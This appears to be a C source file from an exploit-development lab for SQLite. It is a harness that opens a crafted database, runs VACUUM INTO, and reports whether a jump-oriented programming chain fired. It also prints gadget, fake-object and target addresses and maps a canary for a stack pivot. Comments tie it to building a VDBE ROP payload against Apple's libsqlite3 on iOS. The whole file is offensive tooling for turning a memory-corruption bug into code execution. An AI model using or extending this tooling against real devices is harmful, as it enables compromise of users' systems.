  int n, i;
  fprintf(stderr, "NBSEGV sig=%d addr=%p rip=%p\n", sig, si ? si->si_addr : 0,
          (void *)((ucontext_t *)uc)->uc_mcontext.gregs[REG_RIP]);
  n = backtrace(bt, 24);
  for (i = 0; i < n; i++) fprintf(stderr, "  NBSEGV_BT[%d]=%p\n", i, bt[i]);
  if( g_canary ) fprintf(stderr, "XZ_PIVOT_AFTER_SEGV=%08x\n", *g_canary);
  fprintf(stderr, "NBJOP_SUMMARY armed=%d want=%d frees=%ld call=%d target_hits=%d target_x=0x%016lx\n",
          nb_jop_armed, nb_jop_want_arm, nb_jop_free_count, g_jop_call, g_jop_target_hits, g_jop_target_x);
  nb_dump_ftstabs("segv");
  fprintf(stderr, "NBXLOG_SUMMARY(segv) gadget_hits=%lu fn_big=%d fn_small=%d arg=0x%016lx\n",
          g_xlog_gadget_hits, g_xlog_fn_big, g_xlog_fn_small, g_xlog_fn_arg);
  fprintf(stderr, "NBSQL_SUMMARY(segv) hits=%lu by0=%lu by1=%lu by2=%lu last_arg=0x%016lx min_len=%lu max_len=%lu\n",
          g_sqllog_hits, g_sqllog_by[0], g_sqllog_by[1], g_sqllog_by[2], g_sqllog_last_arg,
          g_sqllog_min_len==(unsigned long)-1 ? 0UL : g_sqllog_min_len, g_sqllog_max_len);
  nb_summary_xsc("segv");
  nb_fdcap_summary("segv");
  nb_fdcap_fds("segv");
  _exit(139);
}
static void nb_install(void){
  struct sigaction sa; memset(&sa, 0, sizeof(sa));
  sa.sa_sigaction = nb_segv; sa.sa_flags = SA_SIGINFO;
  sigaction(SIGSEGV, &sa, 0); sigaction(SIGBUS, &sa, 0);
}

unsigned char xz_fake_leaf[4096] __attribute__((used));

/* ---------------- ro-sql-lab additions ----------------
 * Read-only SQL strings (mirror of candidate strings present in the Apple
 * libsqlite3 27.3 __TEXT.__cstring; cf. agents/vdbe-rop/dsc_sql_strings.txt).
 * The goal: use one as OP_SqlExec p4 AND as the open() path pointer, so the
 * payload writes NO SQL text dwords (17 dwords = 20 opcodes iOS). */
static const char nb_ro_sql_0[]  __attribute__((used)) = "PRAGMA table_list";
static const char nb_ro_sql_1[]  __attribute__((used)) = "PRAGMA user_version";
static const char nb_ro_sql_2[]  __attribute__((used)) = "PRAGMA page_count";
static const char nb_ro_sql_3[]  __attribute__((used)) = "PRAGMA schema_version";
static const char nb_ro_sql_4[]  __attribute__((used)) = "PRAGMA integrity_check";
static const char nb_ro_sql_5[]  __attribute__((used)) = "PRAGMA main.cache_size";
static const char nb_ro_sql_6[]  __attribute__((used)) = "PRAGMA database_list";
static const char nb_ro_sql_7[]  __attribute__((used)) = "SELECT 1 FROM sqlite_master LIMIT 1";
static const char nb_ro_sql_8[]  __attribute__((used)) = "PRAGMA foreign_keys=OFF;";
static const char nb_ro_sql_9[]  __attribute__((used)) = "PRAGMA writable_schema=ON;";
static const char nb_ro_sql_10[] __attribute__((used)) = "PRAGMA writable_schema=OFF;";
static const char nb_ro_sql_11[] __attribute__((used)) = "PRAGMA defer_foreign_keys = 1";
static const char nb_ro_sql_12[] __attribute__((used)) = "BEGIN EXCLUSIVE;";
static const char nb_ro_sql_13[] __attribute__((used)) = "ROLLBACK";
static const char *const nb_ro_sql_all[14] = {
  nb_ro_sql_0, nb_ro_sql_1, nb_ro_sql_2, nb_ro_sql_3, nb_ro_sql_4, nb_ro_sql_5,
  nb_ro_sql_6, nb_ro_sql_7, nb_ro_sql_8, nb_ro_sql_9, nb_ro_sql_10, nb_ro_sql_11,
  nb_ro_sql_12, nb_ro_sql_13
};
static void nb_rocheck(void){
  FILE *f = fopen("/proc/self/maps", "r");
  char line[512];
  int seen[14] = {0};
  if( !f ) return;
  while( fgets(line, sizeof line, f) ){
    unsigned long a = 0, b = 0; char perms[8] = "";
    int i;
    if( sscanf(line, "%lx-%lx %4s", &a, &b, perms) != 3 ) continue;
    for( i = 0; i < 14; i++ ){
      unsigned long p = (unsigned long)nb_ro_sql_all[i];
      if( p >= a && p < b && !seen[i] ){
        seen[i] = 1;
        printf("NBRO_MAP ro%d=0x%lx perms=%s text=\"%s\"\n", i, p, perms, nb_ro_sql_all[i]);
      }
    }
  }
  fclose(f);
}

int main(int argc, char **argv) {

  sqlite3 *db = 0;
  char sql[2048];
  char *err = 0;
  int rc;
  const char *low, *v;
  void *probe;
  uintptr_t base;
  nb_install();
  nb_asys_munmap_slot = (unsigned long)&nb_lab_fake_munmap;
  if (argc >= 2 && strcmp(argv[1], "probe") == 0) {
    nb_rocheck();
    printf("NBRO_ADDR ro0=%p ro1=%p ro2=%p ro3=%p ro4=%p ro5=%p ro6=%p ro7=%p"
           " ro8=%p ro9=%p ro10=%p ro11=%p ro12=%p ro13=%p\n",
           (void *)nb_ro_sql_0, (void *)nb_ro_sql_1, (void *)nb_ro_sql_2, (void *)nb_ro_sql_3,
           (void *)nb_ro_sql_4, (void *)nb_ro_sql_5, (void *)nb_ro_sql_6, (void *)nb_ro_sql_7,
           (void *)nb_ro_sql_8, (void *)nb_ro_sql_9, (void *)nb_ro_sql_10, (void *)nb_ro_sql_11,
           (void *)nb_ro_sql_12, (void *)nb_ro_sql_13);
    printf("NBXSC_ADDR xlog=%p plogarg=%p xsqllog=%p psqllogarg=%p xtest=%p blocal=%p"
           " gadget=%p target=%p target2=%p dispa=%p unixclose=%p write8=%p"
           " munmapslot=%p a0=%p a0b=%p src=%p src2=%p sql_text=%p"
           " write_target=%p write_target2=%p\n",
           nb_xlog_cfg_xlog(), nb_xlog_cfg_plogarg(), nb_sqllog_cfg_xsqllog(),
           nb_sqllog_cfg_psqllogarg(), nb_xlog_cfg_xtest(),
           nb_xlog_cfg_blocal(), (void *)nb_xlog_gadget, (void *)nb_sqllog_target,
           (void *)nb_sqllog_target2, (void *)nb_dispA, (void *)nb_unixclose,
           (void *)nb_write8_thunk, (void *)&nb_asys_munmap_slot,
           (void *)nb_fake_unixfile, (void *)nb_fake_unixfile2, (void *)nb_src,
           (void *)nb_src2, (void *)nb_sql_text, (void *)&nb_write_target,
           (void *)&nb_write_target2);
    printf("NBFC_ADDR open=%p open1=%p creat=%p write=%p ftrunc=%p fchmod=%p close=%p mkdir=%p unlink=%p"
           " dispR=%p cells=%p pad_before=%p pad_between=%p\n",
           (void *)nb_lab_open, (void *)nb_lab_open1, (void *)nb_lab_creat, (void *)nb_lab_write, (void *)nb_lab_ftruncate,
           (void *)nb_lab_fchmod, (void *)nb_lab_close, (void *)nb_lab_mkdir, (void *)nb_lab_unlink,
           (void *)nb_dispR, (void *)nb_cells, (void *)nb_pad_before, (void *)nb_pad_between);
    printf("NBRR_ADDR dispRreal=%p dispC=%p open2=%p pwrite=%p lseek=%p\n",
           (void *)nb_dispR_real, (void *)nb_dispC, (void *)nb_lab_open2,
           (void *)nb_lab_pwrite, (void *)nb_lab_lseek);
    return 0;
  }
  if (argc < 4 || strcmp(argv[1], "run") != 0) {
    fprintf(stderr, "usage: %s run <db> <out> | %s probe\n", argv[0], argv[0]);
    return 1;
  }
  v = getenv("NB_JOP_ARM");
  if( v && v[0]=='1' ){ nb_jop_want_arm = 1; }
  v = getenv("NB_JOP_CALL");
  if( v && v[0]=='1' ){ g_jop_call = 1; }
  v = getenv("NB_JOP_TRACE");
  if( v && v[0]=='0' ){ g_jop_trace = 0; }
  v = getenv("NB_JOP_BT");
  if( v && v[0]=='1' ){ g_jop_bt = 1; }
  v = getenv("NB_FF_TRACE");
  if( v && v[0]=='1' ){ nb_ff_trace = 1; }
  v = getenv("NB_XLOG_TRACE");
  if( v && v[0]=='1' ){ nb_xlog_trace = 1; }
  v = getenv("NB_SQLLOG_TRACE");
  if( v && v[0]=='1' ){ nb_sqllog_trace = 1; }
  v = getenv("NB_SQLLOG_DUMP");
  if( v && v[0]=='1' ){ g_sqllog_dump = 1; }
  v = getenv("NB_JOP_MEMTRACE");
  if( v && v[0]=='1' ){ nb_jop_memtrace = 1; }
  v = getenv("NB_JOP_MAX");
  if( v && v[0] ){ g_jop_max = atol(v); }
  fprintf(stderr, "NBJOP_SETUP want_arm=%d call=%d trace=%d max=%ld target=%p\n",
          nb_jop_want_arm, g_jop_call, g_jop_trace, g_jop_max, (void *)nb_jop_target);
  low = getenv("XZ_PIVOT_LOW");
  if (low && low[0]) {
    probe = mmap(NULL, 0x1000, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (probe == MAP_FAILED) { perror("probe mmap"); return 1; }
    base = (((uintptr_t)probe & ~(uintptr_t)0xffffffffULL)
            | (uintptr_t)(strtoull(low, 0, 16) - 0x1000));
    munmap(probe, 0x1000);
    void *m = mmap((void *)base, 0x4000, PROT_READ | PROT_WRITE,
                   MAP_PRIVATE | MAP_ANONYMOUS | MAP_FIXED, -1, 0);
    if (m == MAP_FAILED) { perror("canary mmap"); return 1; }
    g_canary = (volatile uint32_t *)(base + 0x1000);
    *g_canary = 0x11111111u;
    fprintf(stderr, "XZ_PIVOT_CANARY=%p low=%08x\n", (void *)g_canary,
            (unsigned)(uintptr_t)g_canary);
  }
  fprintf(stderr, "XZ_FAKE_LEAF_ADDR=%p\n", (void *)xz_fake_leaf);
  rc = sqlite3_open_v2(argv[2], &db, SQLITE_OPEN_READONLY, 0);
  if (rc != SQLITE_OK) {
    fprintf(stderr, "open(%s) rc=%d: %s\n", argv[2], rc,
            db ? sqlite3_errmsg(db) : "(no db)");
    return 2;
  }
  remove(argv[3]);
  nb_fdcap_fds("before_vacuum");
  snprintf(sql, sizeof(sql), "VACUUM main INTO '%s'", argv[3]);
  rc = sqlite3_exec(db, sql, 0, 0, &err);
  printf("VACUUM main INTO '%s': rc=%d extended=%d err=%s\n",
         argv[3], rc, sqlite3_extended_errcode(db), err ? err : "(none)");
  sqlite3_free(err);
  sqlite3_close(db);
  if( g_canary ) fprintf(stderr, "XZ_PIVOT_VALUE=%08x qword=%08x%08x\n", *g_canary,
        ((volatile uint32_t *)g_canary)[1], ((volatile uint32_t *)g_canary)[0]);
  fprintf(stderr, "NBJOP_SUMMARY armed=%d want=%d frees=%ld call=%d target_hits=%d target_x=0x%016lx\n",
          nb_jop_armed, nb_jop_want_arm, nb_jop_free_count, g_jop_call, g_jop_target_hits, g_jop_target_x);
  nb_dump_ftstabs("end");
  fprintf(stderr, "NBXLOG_SUMMARY gadget_hits=%lu fn_big=%d fn_small=%d arg=0x%016lx\n",
          g_xlog_gadget_hits, g_xlog_fn_big, g_xlog_fn_small, g_xlog_fn_arg);
  if( g_sqllog_hits ){
    fprintf(stderr, "NBSQL_SUMMARY hits=%lu by0=%lu by1=%lu by2=%lu last_arg=0x%016lx min_len=%lu max_len=%lu\n",
            g_sqllog_hits, g_sqllog_by[0], g_sqllog_by[1], g_sqllog_by[2], g_sqllog_last_arg,
            g_sqllog_min_len==(unsigned long)-1 ? 0UL : g_sqllog_min_len, g_sqllog_max_len);
  }
  nb_summary_xsc("end");
  return rc == SQLITE_OK ? 0 : 3;
}
